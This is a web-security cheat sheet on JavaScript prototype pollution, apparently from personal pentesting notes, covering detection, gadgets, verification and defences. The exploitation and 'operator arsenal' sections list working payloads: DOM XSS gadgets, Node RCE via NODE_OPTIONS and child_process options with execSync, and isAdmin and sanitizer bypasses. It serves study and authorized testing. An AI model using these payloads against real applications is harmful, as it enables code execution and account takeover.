# 🧪 Prototype Pollution
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** JavaScript (client or Node) merges attacker-controlled keys into objects, letting you write to `Object.prototype` via `__proto__`/`constructor.prototype`.
>
> **FLOW:** FIND MERGE SINK → POLLUTE `__proto__` → FIND A GADGET THAT READS THE POLLUTED PROP → XSS / RCE / BYPASS
>
> **PRIMARY CHECKS:** `?__proto__[x]=y` · `{"__proto__":{"x":"y"}}` · `constructor.prototype`
>
> **GOAL:** Client-side DOM XSS, server-side RCE (Node), or auth/logic bypass.

---

## 🎯 OBJECTIVE

In JS every object inherits from `Object.prototype`. If code recursively merges your input (query string, JSON, `Object.assign`-style) without blocking `__proto__`, you can add a property that **every object** then appears to have. Pollution alone is inert — you need a **gadget**: code that later reads that property and does something dangerous with it.

---

# 🔎 01 — DETECTION

> [!CHECK]
> Inject a prototype property, then check whether a *plain* object suddenly has it.
```text
# URL / query (client-side)
?__proto__[polluted]=yes
?constructor[prototype][polluted]=yes
```
```js
// In console: did it stick to Object.prototype?
({}).polluted        // → "yes"  = polluted
```
```json
// JSON body (server-side Node)
{"__proto__":{"polluted":"yes"}}
```
> [!TIP]
> Burp's **DOM Invader** has a prototype-pollution mode that finds sources, confirms pollution, and even scans for gadgets automatically.

---

# 💥 02 — EXPLOITATION (pollution → gadget)

## Client-side → DOM XSS
> [!WHEN]
> A sink reads a config-like property you can pollute (e.g. a library reads `config.transport_url` / `hitCallback` / `sanitize`).
```text
?__proto__[transport_url]=data:,alert(1);
?__proto__[hitCallback]=alert(document.domain)
# pollute a property that ends up in innerHTML / script src
```

## Server-side (Node) → RCE
> [!WHEN]
> A gadget flows into `child_process` spawn options (`NODE_OPTIONS`, `shell`, `env`) or template options.
```json
{"__proto__":{"NODE_OPTIONS":"--require /proc/self/environ"}}
{"__proto__":{"shell":"node","argv0":"console.log(require('child_process').execSync('id').toString())//"}}
```

## Logic / auth bypass
```json
{"__proto__":{"isAdmin":true}}        // if code checks user.isAdmin on a fresh object
{"__proto__":{"canView":true}}
```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> `({}).yourProp` returns your value (pollution proven), then a gadget fires: XSS alert in the DOM case, `id` output / OAST hit in the Node RCE case, or a privilege flag that shouldn't be set becomes true.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Block `__proto__`/`constructor`/`prototype` keys | In any recursive merge/clone |
| `Object.create(null)` / `Map` | Objects with no prototype can't be polluted |
| `Object.freeze(Object.prototype)` | Defence in depth |
| Validate against a schema | Reject unexpected keys entirely |

---

# ⚡ 05 — QUICK REFERENCE

| Context | Payload |
|---|---|
| Query | `?__proto__[polluted]=yes` |
| JSON | `{"__proto__":{"polluted":"yes"}}` |
| Alt vector | `?constructor[prototype][x]=y` |
| Confirm | `({}).polluted` in console |
| Node RCE | `{"__proto__":{"NODE_OPTIONS":"..."}}` |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **Pollution + gadget = impact; pollution alone does nothing.** First prove you can write to `Object.prototype` (`({}).x` returns your value). Then find code that reads an unexpected inherited property and routes it to a sink — DOM XSS client-side, `child_process`/template options for Node RCE, or a privilege flag for logic bypass. DOM Invader finds both halves fast.

---

# 🧰 OPERATOR ARSENAL

### Pollution vectors
```text
?__proto__[x]=y                 ?__proto__.x=y
?constructor[prototype][x]=y
{"__proto__":{"x":"y"}}         {"constructor":{"prototype":{"x":"y"}}}
```
### Confirm (DevTools)
```javascript
({}).x        // → "y"  = Object.prototype polluted
Object.prototype   // inspect for stuck props
```
### Known gadgets
```text
Client XSS : __proto__[transport_url]=data:,alert(1);   __proto__[hitCallback]=alert()
             __proto__[src] / [innerHTML] into a sink
Node RCE   : __proto__[NODE_OPTIONS]=--require=/proc/self/environ
             __proto__[shell]/[argv0]/[env] into child_process spawn
Bypass     : __proto__[sanitize]=false (disable a sanitizer gadget)
```
```text
Tool: Burp DOM Invader → Prototype Pollution mode (finds source, pollution, AND gadget)
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Proved pollution (`({}).x` returns value) client and/or server side
> - [ ] Hunted a gadget that reads the polluted prop (DOM Invader)
> - [ ] Client → DOM XSS; Node → child_process RCE; or logic/auth bypass
> - [ ] Tested both `__proto__` and `constructor.prototype` paths

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
